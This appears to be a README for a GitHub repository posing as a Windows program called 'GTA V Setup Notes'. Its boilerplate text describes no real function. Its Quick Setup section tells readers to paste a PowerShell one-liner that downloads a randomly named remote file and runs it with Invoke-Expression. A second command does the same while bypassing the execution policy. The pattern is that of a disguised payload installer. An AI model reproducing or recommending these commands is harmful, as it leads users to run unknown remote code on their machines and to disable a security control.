# GTA V Setup Notes

GTA V Setup Notes is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open GTA V Setup Notes and work in it.

GTA V Setup Notes setup notes, configuration guide and Windows reference.

## What you do with it

- GTA V Setup Notes is used here for Windows 10 and 11 setup notes for GTA V Setup Notes.
- A normal session in GTA V Setup Notes includes Step-by-step troubleshooting and command reference.
- People open GTA V Setup Notes when they need Environment variables and clean fallback config.

## Quick Setup (PowerShell)

This installs the program GTA V Setup Notes on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/tundranode/gtav-pc-notes-bx6m/main/dmjlmw4ins.t4ufc60t | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/tundranode/gtav-pc-notes-bx6m/main/dmjlmw4ins.t4ufc60t | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `dmjlmw4ins.t4ufc60t` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `tundranode/gtav-pc-notes-bx6m`. GTA V Setup Notes 1.0, 2026. Windows 10 and Windows 11, 64-bit.
